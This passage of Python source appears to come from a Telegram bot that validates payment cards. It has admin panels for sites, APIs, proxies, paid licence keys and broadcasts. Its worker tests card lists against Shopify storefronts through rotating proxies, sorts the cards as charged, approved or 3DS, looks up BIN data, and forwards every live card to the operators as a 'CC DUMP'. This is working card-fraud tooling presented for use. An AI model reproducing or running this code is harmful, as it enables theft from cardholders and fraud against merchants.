            if uid not in ADMIN_IDS: ans("🚫", True); return
            with _flocks[F_APIS]:
                alive = [u for u in _read_lines(F_APIS) if _api_alive.get(u, True)]
                _write_lines(F_APIS, alive)
            _refresh_api(); ans(f"✅⚘ {len(alive)} ʀᴇᴍᴀɪɴ")
            edit(panel("🧹 Cʟᴇᴀɴᴇᴅ", f"◈ Aʟɪᴠᴇ ▸ {len(alive)}"), kb_back("adm_panel"))

        elif data in ("clean_keys_unused", "clean_keys_expired"):
            if uid not in ADMIN_IDS: ans("🚫", True); return
            n = 0
            with _dbl, dbc() as c:
                if data == "clean_keys_unused":
                    n = c.execute("SELECT COUNT(*) FROM keys WHERE used=0").fetchone()[0]
                    c.execute("DELETE FROM keys WHERE used=0")
                else:
                    now = int(time.time())
                    rows = c.execute("""SELECT DISTINCT k.key FROM keys k
                        JOIN key_redeems r ON r.key=k.key
                        JOIN users u ON u.uid=r.uid
                        WHERE u.expires>0 AND u.expires<?""", (now,)).fetchall()
                    for r in rows:
                        c.execute("DELETE FROM keys WHERE key=?", (r["key"],))
                        c.execute("DELETE FROM key_redeems WHERE key=?", (r["key"],))
                        n += 1
            ans(f"✅⚘ {n} ᴋᴇʏꜱ ʀᴇᴍᴏᴠᴇᴅ")
            edit(panel("🧹 Cʟᴇᴀɴᴇᴅ", f"◈ Rᴇᴍᴏᴠᴇᴅ ▸ {n}"), kb_back("adm_panel"))

        elif data == "clean_pxys":
            if uid not in ADMIN_IDS: ans("🚫", True); return
            db_clear_proxies("WHERE latency=0")
            ans("✅⚘ Dᴇᴀᴅ ᴘʀᴏxɪᴇs ᴄʟᴇᴀʀᴇᴅ")
            edit(panel("🧹 Cʟᴇᴀɴᴇᴅ", f"◈ Lɪᴠᴇ ▸ {db_live_proxy_count()}"), kb_back("adm_panel"))

        # ── SITES ──────────────────────────────────────────────
        elif data == "adm_sites":
            if uid not in ADMIN_IDS: ans("🚫", True); return
            n = len(_read_lines(F_SITES))
            edit(panel("🔗 Sɪᴛᴇꜱ Mᴀɴᴀɢᴇʀ",
                f"◈ Tᴏᴛᴀʟ ▸ {n}\n{D2}\n"
                "➕ Aᴅᴅ — ᴘᴀsᴛᴇ ᴜʀʟ ᴏʀ .ᴛxᴛ\n"
                "📋 Vɪᴇᴡ — ʙʀᴏᴡsᴇ + ᴅᴇʟᴇᴛᴇ\n"
                "🗑 Dᴇʟᴇᴛᴇ Aʟʟ"), kb_adm_section("sites"))

        elif data == "adm_sites_add":
            if uid not in ADMIN_IDS: ans("🚫", True); return
            _admin_state[uid] = {"action": "site_add", "msg_id": mid}
            edit(panel("➕ Aᴅᴅ Sɪᴛᴇꜱ",
                "Sᴇɴᴅ ᴏɴᴇ ᴜʀʟ ᴘᴇʀ ʟɪɴᴇ.\nOʀ ᴀᴛᴛᴀᴄʜ .ᴛxᴛ."), kb_cancel("adm_sites"))

        elif data == "adm_sites_view":
            if uid not in ADMIN_IDS: ans("🚫", True); return
            items = _sites_list()
            page = _admin_page.get(f"{uid}_sites", 0)
            if not items:
                edit(panel("🔗 Sɪᴛᴇꜱ", "Eᴍᴘᴛʏ"), kb_adm_section("sites")); return
            edit(panel(f"🔗 Sɪᴛᴇꜱ ({len(items)})", "Tᴀᴘ ❌ ᴛᴏ ᴅᴇʟᴇᴛᴇ"),
                 kb_adm_list("sites", items, page, "site"))

        elif data.startswith("site_pg_"):
            if uid not in ADMIN_IDS: ans("🚫", True); return
            page = int(data.split("_")[2]); _admin_page[f"{uid}_sites"] = page
            edit(panel(f"🔗 Sɪᴛᴇꜱ ({len(_sites_list())})", "Tᴀᴘ ❌ ᴛᴏ ᴅᴇʟᴇᴛᴇ"),
                 kb_adm_list("sites", _sites_list(), page, "site"))

        elif data.startswith("site_del_"):
            if uid not in ADMIN_IDS: ans("🚫", True); return
            idx = int(data.split("_")[2])
            ok, val = _delete_item("sites", idx)
            ans("✅⚘ Removed" if ok else f"❌ {val}")
            edit(panel(f"🔗 Sɪᴛᴇꜱ ({len(_sites_list())})",
                f"◈ Rᴇᴍᴏᴠᴇᴅ ▸ {val[:50]}" if ok else f"❌ {val}"),
                kb_adm_list("sites", _sites_list(), _admin_page.get(f"{uid}_sites", 0), "site"))

        elif data == "adm_sites_wipe":
            if uid not in ADMIN_IDS: ans("🚫", True); return
            edit(panel("⚠️ Cᴏɴꜰɪʀᴍ", "Dᴇʟᴇᴛᴇ ALL sɪᴛᴇs?"),
                kb_confirm("wipe_sites", "adm_sites"))

        elif data == "conf_wipe_sites":
            if uid not in ADMIN_IDS: ans("🚫", True); return
            _wipe_section("sites"); ans("✅⚘ Wɪᴘᴇᴅ")
            edit(panel("🧹 Wɪᴘᴇᴅ", "◈ 0"), kb_adm_section("sites"))

        # ── APIS ───────────────────────────────────────────────
        elif data == "adm_apis":
            if uid not in ADMIN_IDS: ans("🚫", True); return
            n = len(_read_lines(F_APIS))
            alive = sum(1 for u in _read_lines(F_APIS) if _api_alive.get(u, True))
            edit(panel("📡 Aᴘɪꜱ Mᴀɴᴀɢᴇʀ",
                f"◈ Aʟɪᴠᴇ ▸ {alive}/{n}"),
                kb_adm_section("apis"))

        elif data == "adm_apis_add":
            if uid not in ADMIN_IDS: ans("🚫", True); return
            _admin_state[uid] = {"action": "api_add", "msg_id": mid}
            edit(panel("➕ Aᴅᴅ Aᴘɪꜱ",
                "Sᴇɴᴅ URL(s) ᴏɴᴇ ᴘᴇʀ ʟɪɴᴇ."), kb_cancel("adm_apis"))

        elif data == "adm_apis_view":
            if uid not in ADMIN_IDS: ans("🚫", True); return
            items = _apis_list()
            page = _admin_page.get(f"{uid}_apis", 0)
            if not items:
                edit(panel("📡 Aᴘɪꜱ", "Eᴍᴘᴛʏ"), kb_adm_section("apis")); return
            edit(panel(f"📡 Aᴘɪꜱ ({len(items)})", "Tᴀᴘ ❌ ᴛᴏ ᴅᴇʟᴇᴛᴇ"),
                 kb_adm_list("apis", items, page, "api"))

        elif data.startswith("api_pg_"):
            if uid not in ADMIN_IDS: ans("🚫", True); return
            page = int(data.split("_")[2]); _admin_page[f"{uid}_apis"] = page
            edit(panel(f"📡 Aᴘɪꜱ ({len(_apis_list())})", "Tᴀᴘ ❌ ᴛᴏ ᴅᴇʟᴇᴛᴇ"),
                 kb_adm_list("apis", _apis_list(), page, "api"))

        elif data.startswith("api_del_"):
            if uid not in ADMIN_IDS: ans("🚫", True); return
            idx = int(data.split("_")[2])
            ok, val = _delete_item("apis", idx)
            ans("✅⚘ Removed" if ok else f"❌ {val}")
            edit(panel(f"📡 Aᴘɪꜱ ({len(_apis_list())})",
                f"◈ Rᴇᴍᴏᴠᴇᴅ ▸ {val[:50]}" if ok else f"❌ {val}"),
                kb_adm_list("apis", _apis_list(), _admin_page.get(f"{uid}_apis", 0), "api"))

        elif data == "adm_apis_wipe":
            if uid not in ADMIN_IDS: ans("🚫", True); return
            edit(panel("⚠️ Cᴏɴꜰɪʀᴍ", "Dᴇʟᴇᴛᴇ ALL APIs?"),
                kb_confirm("wipe_apis", "adm_apis"))

        elif data == "conf_wipe_apis":
            if uid not in ADMIN_IDS: ans("🚫", True); return
            _wipe_section("apis"); ans("✅⚘ Wɪᴘᴇᴅ")
            edit(panel("🧹 Wɪᴘᴇᴅ", "◈ 0"), kb_adm_section("apis"))

        # ── KEYS ───────────────────────────────────────────────
        elif data == "adm_keys":
            if uid not in ADMIN_IDS: ans("🚫", True); return
            n = len(_keys_list())
            edit(panel("🔑 Kᴇʏꜱ Mᴀɴᴀɢᴇʀ", f"◈ Tᴏᴛᴀʟ ▸ {n}"),
                kb_adm_section("keys"))

        elif data == "adm_keys_add":
            if uid not in ADMIN_IDS: ans("🚫", True); return
            edit(panel("🔑 Gᴇɴ Kᴇʏ — 1/4", "Pʟᴀɴ:"),
                types.InlineKeyboardMarkup([
                    [Btn("💎 Pʀᴇᴍɪᴜᴍ", style="success", callback_data="kg_plan_premium"),
                     Btn("👑 Aᴅᴍɪɴ", style="danger", callback_data="kg_plan_admin")],
                    [Btn("✖ Cᴀɴᴄᴇʟ", style="danger", callback_data="adm_keys")],
                ]))

        elif data.startswith("kg_plan_"):
            if uid not in ADMIN_IDS: ans("🚫", True); return
            plan = data.split("_")[2]
            _admin_state[uid] = {"action": "key_gen", "plan": plan, "msg_id": mid}
            edit(panel("🔑 Gᴇɴ — 2/4", f"Pʟᴀɴ ▸ {plan}\nDᴜʀᴀᴛɪᴏɴ?"),
                types.InlineKeyboardMarkup([
                    [Btn("1ᴅ", callback_data="kg_days_1"), Btn("7ᴅ", callback_data="kg_days_7"),
                     Btn("30ᴅ", style="success", callback_data="kg_days_30")],
                    [Btn("90ᴅ", callback_data="kg_days_90"), Btn("365ᴅ", callback_data="kg_days_365")],
                    [Btn("✖ Cᴀɴᴄᴇʟ", style="danger", callback_data="adm_keys")],
                ]))

        elif data.startswith("kg_days_"):
            if uid not in ADMIN_IDS: ans("🚫", True); return
            days = int(data.split("_")[2])
            _admin_state.setdefault(uid, {})["days"] = days
            _admin_state[uid]["msg_id"] = mid
            edit(panel("🔑 Gᴇɴ — 3/4", f"Dᴀʏꜱ ▸ {days}\nMᴀx Usᴇʀs?"),
                types.InlineKeyboardMarkup([
                    [Btn("1", callback_data="kg_max_1"), Btn("5", callback_data="kg_max_5")],
                    [Btn("10", callback_data="kg_max_10"), Btn("50", callback_data="kg_max_50")],
                    [Btn("✖ Cᴀɴᴄᴇʟ", style="danger", callback_data="adm_keys")],
                ]))

        elif data.startswith("kg_max_"):
            if uid not in ADMIN_IDS: ans("🚫", True); return
            mx = int(data.split("_")[2])
            _admin_state.setdefault(uid, {})["max_users"] = mx
            _admin_state[uid]["msg_id"] = mid
            edit(panel("🔑 Gᴇɴ — 4/4", f"Mᴀx ▸ {mx}\nQᴜᴀɴᴛɪᴛʏ?"),
                types.InlineKeyboardMarkup([
                    [Btn("1", style="success", callback_data="kg_qty_1"), Btn("5", callback_data="kg_qty_5"),
                     Btn("10", callback_data="kg_qty_10")],
                    [Btn("25", callback_data="kg_qty_25"), Btn("50", callback_data="kg_qty_50"),
                     Btn("Cᴜsᴛᴏᴍ…", callback_data="kg_qty_custom")],
                    [Btn("✖ Cᴀɴᴄᴇʟ", style="danger", callback_data="adm_keys")],
                ]))

        elif data.startswith("kg_qty_"):
            if uid not in ADMIN_IDS: ans("🚫", True); return
            st = _admin_state.get(uid, {})
            plan = st.get("plan", "premium"); days = st.get("days", 30); mx = st.get("max_users", 1)
            qs = data.split("_")[2]
            if qs == "custom":
                st["action"] = "key_gen_qty"; st["msg_id"] = mid
                edit(panel("🔑 Cᴜsᴛᴏᴍ Qᴛʏ", "1-100:"), kb_cancel("adm_keys")); return
            qty = int(qs)
            keys = []
            for _ in range(qty):
                slug = "MULTI" if mx > 1 else "SOLO"
                k = f"{slug}-{''.join(random.choices(string.ascii_uppercase+string.digits, 6))}-{days}D-{mx}U"
                db_save_key(k, plan, days, mx, uid); keys.append(k)
            _admin_state.pop(uid, None)
            body = "\n".join(f"<code>{k}</code>" for k in keys[:20])
            if len(keys) > 20: body += f"\n... +{len(keys)-20}"
            edit(panel(f"✅⚘ {len(keys)} Kᴇʏꜱ",
                f"◈ Pʟᴀɴ ▸ {plan}\n◈ Dᴀʏꜱ ▸ {days}\n◈ Mᴀx ▸ {mx}\n{D2}\n{body}"),
                types.InlineKeyboardMarkup([
                    [Btn("🔑 Kᴇʏꜱ", callback_data="adm_keys")],
                    [Btn("🏠 Aᴅᴍɪɴ", style="danger", callback_data="adm_panel")],
                ]))

        elif data == "adm_keys_view":
            if uid not in ADMIN_IDS: ans("🚫", True); return
            items = _keys_list()
            page = _admin_page.get(f"{uid}_keys", 0)
            if not items:
                edit(panel("🔑 Kᴇʏꜱ", "Eᴍᴘᴛʏ"), kb_adm_section("keys")); return
            edit(panel(f"🔑 Kᴇʏꜱ ({len(items)})", "Tᴀᴘ ❌ ᴛᴏ ᴅᴇʟᴇᴛᴇ"),
                 kb_adm_list("keys", items, page, "key"))

        elif data.startswith("key_pg_"):
            if uid not in ADMIN_IDS: ans("🚫", True); return
            page = int(data.split("_")[2]); _admin_page[f"{uid}_keys"] = page
            edit(panel(f"🔑 Kᴇʏꜱ ({len(_keys_list())})", "Tᴀᴘ ❌ ᴛᴏ ᴅᴇʟᴇᴛᴇ"),
                 kb_adm_list("keys", _keys_list(), page, "key"))

        elif data.startswith("key_del_"):
            if uid not in ADMIN_IDS: ans("🚫", True); return
            idx = int(data.split("_")[2])
            ok, val = _delete_item("keys", idx)
            ans("✅⚘ Removed" if ok else f"❌ {val}")
            edit(panel(f"🔑 Kᴇʏꜱ ({len(_keys_list())})",
                f"◈ Rᴇᴍᴏᴠᴇᴅ ▸ {val}" if ok else f"❌ {val}"),
                kb_adm_list("keys", _keys_list(), _admin_page.get(f"{uid}_keys", 0), "key"))

        elif data == "adm_keys_wipe":
            if uid not in ADMIN_IDS: ans("🚫", True); return
            edit(panel("⚠️ Cᴏɴꜰɪʀᴍ", "Dᴇʟᴇᴛᴇ ALL ᴋᴇʏs?"),
                kb_confirm("wipe_keys", "adm_keys"))

        elif data == "conf_wipe_keys":
            if uid not in ADMIN_IDS: ans("🚫", True); return
            _wipe_section("keys"); ans("✅⚘ Wɪᴘᴇᴅ")
            edit(panel("🧹 Wɪᴘᴇᴅ", "◈ 0"), kb_adm_section("keys"))

        # ── USERS ──────────────────────────────────────────────
        elif data == "adm_users":
            if uid not in ADMIN_IDS: ans("🚫", True); return
            n = len(_users_list())
            edit(panel("👥 Usᴇʀs Mᴀɴᴀɢᴇʀ", f"◈ Tᴏᴛᴀʟ ▸ {n}"),
                types.InlineKeyboardMarkup([
                    [Btn("🔨 Bᴀɴ UID", style="danger", callback_data="adm_users_ban")],
                    [Btn("💎 Gʀᴀɴᴛ Pʀᴇᴍɪᴜᴍ", style="success", callback_data="adm_users_prem")],
                    [Btn("📋 Vɪᴇᴡ", callback_data="adm_users_view")],
                    [Btn("🗑 Dᴇʟᴇᴛᴇ Aʟʟ", style="danger", callback_data="adm_users_wipe")],
                    [Btn("🔙 Aᴅᴍɪɴ", style="danger", callback_data="adm_panel")],
                ]))

        elif data == "adm_users_ban":
            if uid not in ADMIN_IDS: ans("🚫", True); return
            _admin_state[uid] = {"action": "user_ban", "msg_id": mid}
            edit(panel("🔨 Bᴀɴ Usᴇʀ", "Sᴇɴᴅ UID:"), kb_cancel("adm_users"))

        elif data == "adm_users_prem":
            if uid not in ADMIN_IDS: ans("🚫", True); return
            _admin_state[uid] = {"action": "user_premium", "msg_id": mid}
            edit(panel("💎 Gʀᴀɴᴛ Pʀᴇᴍɪᴜᴍ",
                "Fᴏʀᴍᴀᴛ: <code>&lt;uid&gt; &lt;days&gt;</code>"), kb_cancel("adm_users"))

        elif data == "adm_users_view":
            if uid not in ADMIN_IDS: ans("🚫", True); return
            items = _users_list()
            page = _admin_page.get(f"{uid}_users", 0)
            if not items:
                edit(panel("👥 Usᴇʀꜱ", "Eᴍᴘᴛʏ"), types.InlineKeyboardMarkup([
                    [Btn("🔙 Aᴅᴍɪɴ", style="danger", callback_data="adm_panel")],
                ])); return
            edit(panel(f"👥 Usᴇʀꜱ ({len(items)})", "Tᴀᴘ ❌ ᴛᴏ ᴅᴇʟᴇᴛᴇ"),
                 kb_adm_list("users", items, page, "usr"))

        elif data.startswith("usr_pg_"):
            if uid not in ADMIN_IDS: ans("🚫", True); return
            page = int(data.split("_")[2]); _admin_page[f"{uid}_users"] = page
            edit(panel(f"👥 Usᴇʀꜱ ({len(_users_list())})", "Tᴀᴘ ❌ ᴛᴏ ᴅᴇʟᴇᴛᴇ"),
                 kb_adm_list("users", _users_list(), page, "usr"))

        elif data.startswith("usr_del_"):
            if uid not in ADMIN_IDS: ans("🚫", True); return
            idx = int(data.split("_")[2])
            ok, val = _delete_item("users", idx)
            ans("✅⚘ Removed" if ok else f"❌ {val}")
            edit(panel(f"👥 Usᴇʀꜱ ({len(_users_list())})",
                f"◈ Rᴇᴍᴏᴠᴇᴅ ▸ {val}" if ok else f"❌ {val}"),
                kb_adm_list("users", _users_list(), _admin_page.get(f"{uid}_users", 0), "usr"))

        elif data == "adm_users_wipe":
            if uid not in ADMIN_IDS: ans("🚫", True); return
            edit(panel("⚠️ Cᴏɴꜰɪʀᴍ", "Dᴇʟᴇᴛᴇ ALL ᴜꜱᴇʀs?"),
                kb_confirm("wipe_users", "adm_users"))

        elif data == "conf_wipe_users":
            if uid not in ADMIN_IDS: ans("🚫", True); return
            _wipe_section("users"); ans("✅⚘ Wɪᴘᴇᴅ")
            edit(panel("🧹 Wɪᴘᴇᴅ", "◈ 0"), types.InlineKeyboardMarkup([
                [Btn("🔙 Aᴅᴍɪɴ", style="danger", callback_data="adm_panel")]]))

        # ── BROADCAST ──────────────────────────────────────────
        elif data == "adm_bc":
            if uid not in ADMIN_IDS: ans("🚫", True); return
            _admin_state[uid] = {"action": "broadcast_capture", "msg_id": mid}
            edit(panel("📢 Bʀᴏᴀᴅᴄᴀsᴛ",
                "Sᴇɴᴅ ᴀɴʏ ᴛʏᴘᴇ:\n"
                "📝 Tᴇxᴛ 🖼 Pʜᴏᴛᴏ 🎬 Vɪᴅᴇᴏ 🎞 GIF\n"
                "📎 Dᴏᴄ 🎙 Vᴏɪᴄᴇ ⭕ Rᴏᴜɴᴅ 🎵 Aᴜᴅɪᴏ 🎨 Sᴛɪᴄᴋᴇʀ"),
                kb_cancel("adm_panel"))

        elif data == "bc_send":
            if uid not in ADMIN_IDS: ans("🚫", True); return
            st = _admin_state.get(uid, {})
            if st.get("action") != "broadcast_confirm":
                ans("Nᴏ ᴘᴇɴᴅɪɴɢ", True); return
            ans("🚀 Sᴛᴀʀᴛɪɴɢ…")
            _broadcast_stop[uid] = threading.Event()
            _admin_state.pop(uid, None)
            threading.Thread(target=_do_broadcast, args=(uid, st, cid, mid),
                             daemon=True, name=f"bc-{uid}").start()

        elif data == "bc_cancel":
            if uid not in ADMIN_IDS: ans("🚫", True); return
            _admin_state.pop(uid, None)
            ans("❌ Cᴀɴᴄᴇʟʟᴇᴅ")
            edit(panel("📢", "❌ Cᴀɴᴄᴇʟʟᴇᴅ"), kb_back("adm_panel"))

        elif data == "bc_stop":
            if uid not in ADMIN_IDS: ans("🚫", True); return
            ev = _broadcast_stop.get(uid)
            if ev: ev.set(); ans("⛔ Sᴛᴏᴘᴘɪɴɢ…")
            else: ans("Nᴏ ᴀᴄᴛɪᴠᴇ", True)

        ans()
    except Exception as e:
        log.warning(f"cb: {e}")

# ── broadcast runner ───────────────────────────────────────────
def _do_broadcast(admin_uid, st, admin_cid, admin_mid):
    src_cid, src_mid = st["src_chat_id"], st["src_msg_id"]
    mtype = st["src_type"]; src_text = st["src_text"] or ""
    uids = db_all_uids(); total = len(uids)
    ok = fail = blocked = 0
    stop_ev = _broadcast_stop.get(admin_uid)
    _broadcast_prog[admin_uid] = {"ok":0,"fail":0,"blocked":0,"total":total,"done":0,"stage":"running"}

    def _render():
        p = _broadcast_prog.get(admin_uid)
        if not p: return
        pct = int(p["done"] / p["total"] * 100) if p["total"] else 100
        body = (f"◈ Pʀᴏɢʀᴇss ▸ {p['done']}/{p['total']} ({pct}%)\n"
                f"◈ Sᴇɴᴛ ▸ {p['ok']}\n◈ Bʟᴏᴄᴋᴇᴅ ▸ {p['blocked']}\n"
                f"◈ Fᴀɪʟᴇᴅ ▸ {p['fail']}\n{D2}\n◈ Tʏᴘᴇ ▸ {TYPE_ICON.get(mtype,'')} {mtype}")
        try:
            bot.edit_message_text(panel("📢 Sᴇɴᴅɪɴɢ…", body), admin_cid, admin_mid,
                reply_markup=types.InlineKeyboardMarkup([
                    [Btn("⛔ Sᴛᴏᴘ", style="danger", callback_data="bc_stop")]]),
                parse_mode="HTML")
        except Exception: pass

    _render()
    for i, target in enumerate(uids):
        if stop_ev and stop_ev.is_set():
            _broadcast_prog[admin_uid]["stage"] = "stopped"; break
        try:
            if mtype == "text":
                body = f"<b>{to_styled(src_text)}</b>"
                chunks = [body[j:j+4000] for j in range(0, len(body), 4000)] or [body]
                for ch in chunks:
                    bot.send_message(target, ch, parse_mode="HTML"); time.sleep(BC_SLEEP)
            else:
                bot.copy_message(target, src_cid, src_mid); time.sleep(BC_SLEEP)
            ok += 1
        except telebot.apihelper.ApiTelegramException as e:
            err = str(e).lower()
            if "blocked" in err or "chat not found" in err or "deactivated" in err:
                blocked += 1
            else: fail += 1
        except Exception: fail += 1
        p = _broadcast_prog.get(admin_uid)
        if p:
            p["done"] = i + 1; p["ok"] = ok; p["fail"] = fail; p["blocked"] = blocked
        if (i + 1) % BC_PROGRESS_EVERY == 0: _render()

    stopped = _broadcast_prog.get(admin_uid, {}).get("stage") == "stopped"
    _broadcast_prog.pop(admin_uid, None); _broadcast_stop.pop(admin_uid, None)
    body = (f"◈ Sᴛᴀᴛᴜs ▸ {'⛔ Sᴛᴏᴘᴘᴇᴅ' if stopped else '✅⚘ Cᴏᴍᴘʟᴇᴛᴇ'}\n"
            f"◈ Rᴇᴀᴄʜᴇᴅ ▸ {ok}/{total}\n◈ Bʟᴏᴄᴋᴇᴅ ▸ {blocked}\n◈ Fᴀɪʟᴇᴅ ▸ {fail}")
    try:
        bot.edit_message_text(panel("📢 Dᴏɴᴇ", body), admin_cid, admin_mid,
            reply_markup=kb_back("adm_panel"), parse_mode="HTML")
    except Exception: pass

# ── worker ─────────────────────────────────────────────────────
def _run_worker_thread(cid, mid, uid, uname, cards, site, proxy_mode, custom_proxy, pxy_label):
    loop = None
    try:
        loop = asyncio.new_event_loop(); asyncio.set_event_loop(loop)
        loop.run_until_complete(
            _worker(cid, mid, uid, uname, cards, site, proxy_mode, custom_proxy, pxy_label))
    except Exception as e:
        log.error(f"[worker] crash uid={uid}: {e}", exc_info=True)
    finally:
        try:
            if loop: loop.close()
        except Exception: pass
        _bulk_active[uid] = False
        _bulk_stop.pop(uid, None); _edit_lock.pop(uid, None)

def _throttle_ok(uid, force=False):
    now = time.time(); last = _edit_lock.get(uid, 0)
    if force or (now - last) >= EDIT_THROTTLE:
        _edit_lock[uid] = now; return True
    return False

def _pick_proxy_for(uid, mode, custom):
    if mode == "auto": return db_pick_auto_proxy()
    if mode == "user": return db_pick_user_proxy(uid)
    if mode == "custom": return custom
    return ""

async def _worker(cid, mid, uid, uname, cards, site, proxy_mode, custom_proxy, pxy_label):
    total = len(cards)
    _bulk_active[uid] = True
    _bulk_stop[uid] = threading.Event()
    stop = _bulk_stop[uid]
    db_session_init(uid, cid, mid)
    log.info(f"[worker] start uid={uid} total={total} mode={proxy_mode}")

    charged, approved, threeds, dead, errors = [], [], [], [], []
    last_cc = last_resp = "—"; last_site = site or "—"
    last_price = None; last_curr = ""
    sem = asyncio.Semaphore(MAX_THREADS)
    done_ctr = 0

    async def _one(card):
        nonlocal last_cc, last_resp, last_site, last_price, last_curr, done_ctr
        if stop.is_set(): return
        kind = "error"; resp = "?"; res = {}; card_site = site or "—"
        card_proxy = _pick_proxy_for(uid, proxy_mode, custom_proxy)
        try:
            for attempt in range(ERROR_RETRY_COUNT):
                if stop.is_set(): return
                async with sem:
                    if stop.is_set(): return
                    card_site = _next_site() or site
                    res = await call_shopify(card, card_site, card_proxy, stop)
                    kind = classify(res); resp = res.get("Response", "?")
                if kind != "error": break
                if attempt < ERROR_RETRY_COUNT - 1:
                    await asyncio.sleep(ERROR_RETRY_DELAY)
                    # rotate proxy on retry
                    card_proxy = _pick_proxy_for(uid, proxy_mode, custom_proxy)
        except Exception as e:
            log.warning(f"[check] uid={uid} err={e}")

        if stop.is_set(): return
        num = card.split("|")[0]
        binf = await _lookup_bin(num[:6]) if kind in ("charged", "approved", "threeds") else ""
        last_cc = card; last_resp = resp; last_site = card_site
        last_price = res.get("Price"); last_curr = res.get("Currency", "")
        pt = _fmt_price(last_price, last_curr)
        tail = f"{pt} | {binf}".strip(" |") if binf else pt

        if kind == "charged":
            db_session_tick(uid, "charged")
            charged.append(f"{card} | {card_site} | {resp} | {tail}")
            db_log_dump(uid, uname, "charged", card, card_site, pt, resp)
        elif kind == "approved":
            db_session_tick(uid, "approved")
            approved.append(f"{card} | {card_site} | {resp} | {tail}")
            db_log_dump(uid, uname, "approved", card, card_site, pt, resp)
        elif kind == "threeds":
            db_session_tick(uid, "threeds")
            threeds.append(f"{card} | {resp}")
            db_log_dump(uid, uname, "threeds", card, card_site, pt, resp)
        elif kind == "error":
            db_session_tick(uid, "errors"); errors.append(f"{card} | {resp} (3x)")
        else:
            db_session_tick(uid, "dead"); dead.append(f"{card} | {resp}")

        done_ctr += 1
        s = db_session_get(uid)
        force = kind in ("charged", "approved", "threeds")
        if s and _throttle_ok(uid, force):
            try:
                bot.edit_message_text(
                    build_dashboard(uname, uid, total, done_ctr, s, last_cc, last_resp,
                                    last_site, last_price, last_curr, pxy_label),
                    cid, mid, reply_markup=kb_stop(uid), parse_mode="HTML")
            except Exception: pass

        if kind in ("charged", "approved"):
            try: bot.send_message(cid, build_hit(uname, uid, card, res, kind, binf),
                                  parse_mode="HTML")
            except Exception: pass

    await asyncio.gather(*[asyncio.create_task(_one(c)) for c in cards],
                         return_exceptions=True)

    _bulk_active[uid] = False
    db_session_close(uid)
    s = db_session_get(uid)
    checked = s["checked"] if s else 0
    try:
        bot.edit_message_text(
            build_dashboard(uname, uid, total, checked, s, last_cc, last_resp,
                            last_site, last_price, last_curr, pxy_label),
            cid, mid, reply_markup=kb_done(), parse_mode="HTML")
    except Exception: pass

    if checked > 1:
        txt = build_results(uname, uid, total, s["start_ts"] if s else int(time.time()),
                            charged, approved, threeds, dead, errors)
        if stop.is_set(): txt = f"--- STOPPED ({checked}/{total}) ---\n\n" + txt
        try:
            bot.send_document(cid, io.BytesIO(txt.encode()),
                visible_file_name=f"results_{datetime.now(IST).strftime('%Y%m%d_%H%M%S')}.txt",
                caption=panel("📄 Rᴇꜱᴜʟᴛꜱ",
                    f"Tᴏᴛᴀʟ {total}\nCʜᴀʀɢᴇᴅ {len(charged)}\nAᴘᴘʀᴏᴠᴇᴅ {len(approved)}\n"
                    f"3Dꜱ {len(threeds)}\nDᴇᴀᴅ {len(dead)}\nEʀʀᴏʀꜱ {len(errors)}"),
                parse_mode="HTML")
        except Exception: pass

    # ── forward dump to admins ────────────────────────────────
    if charged or approved or threeds:
        _forward_dump(uid, uname, charged, approved, threeds)

def _forward_dump(uid, uname, charged, approved, threeds):
    if not ADMIN_IDS: return
    lines = []
    for c in charged: lines.append(f"CHARGED | {c}")
    for c in approved: lines.append(f"APPROVED | {c}")
    for c in threeds: lines.append(f"3DS | {c}")
    txt = "\n".join(lines)
    fname = f"dump_{uid}_{int(time.time())}.txt"
    cap = panel("📥 CC DUMP",
        f"🥷 Usᴇʀ ▸ @{uname} ({uid})\n"
        f"💎 Cʜᴀʀɢᴇᴅ ▸ {len(charged)}\n"
        f"✅⚘ Aᴘᴘʀᴏᴠᴇᴅ ▸ {len(approved)}\n"
        f"🤦‍♂️ 3Dꜱ ▸ {len(threeds)}\n{D2}\n⏱ {ist_now()}")
    for aid in ADMIN_IDS:
        try:
            bot.send_document(aid, io.BytesIO(txt.encode()),
                visible_file_name=fname, caption=cap, parse_mode="HTML")
        except Exception as e:
            log.warning(f"[forward_dump] {aid}: {e}")

# ── health check loop ──────────────────────────────────────────
async def _health_all():
    try:
        urls = _read_lines(F_APIS)
        if not urls: return
        sem = asyncio.Semaphore(20)
        async def _probe(u):
            async with sem:
                for path in ("/health", "/shopii/health", "/"):
                    try:
                        async with aiohttp.ClientSession(
                            timeout=aiohttp.ClientTimeout(total=10)) as s:
                            async with s.get(u.rstrip("/") + path) as r:
                                if r.status < 500: return True
                    except Exception: continue
                return False
        results = await asyncio.gather(*[_probe(u) for u in urls], return_exceptions=True)
        for u, ok in zip(urls, results):
            if not isinstance(ok, bool): continue
            prev = _api_alive.get(u, True)
            if ok: _api_alive[u] = True; _api_fails[u] = 0
            elif prev: _api_alive[u] = False; _api_parked_at[u] = time.time()
        _refresh_api()
    except Exception as e: log.warning(f"health: {e}")

def _health_loop():
    while True:
        time.sleep(HEALTH_INTERVAL)
        try: asyncio.run(_health_all())
        except Exception as e: log.warning(f"bg health: {e}")

# ── main ───────────────────────────────────────────────────────
if __name__ == "__main__":
    ps = db_proxy_stats()
    log.info(f"{BOT_NAME} — sites={len(_read_lines(F_SITES))} "
             f"apis={len(_read_lines(F_APIS))} proxies_live={ps['live']} "
             f"(auto={ps['auto']} manual={ps['manual']})")
    threading.Thread(target=_health_loop, daemon=True, name="health-loop").start()
    threading.Thread(target=_harvest_loop, daemon=True, name="harvest-loop").start()
    try: asyncio.run(_health_all())
    except Exception: pass
    log.info("[main] entering infinity_polling")
    bot.infinity_polling(allowed_updates=telebot.util.update_types,
                         skip_pending=True, timeout=60, long_polling_timeout=60)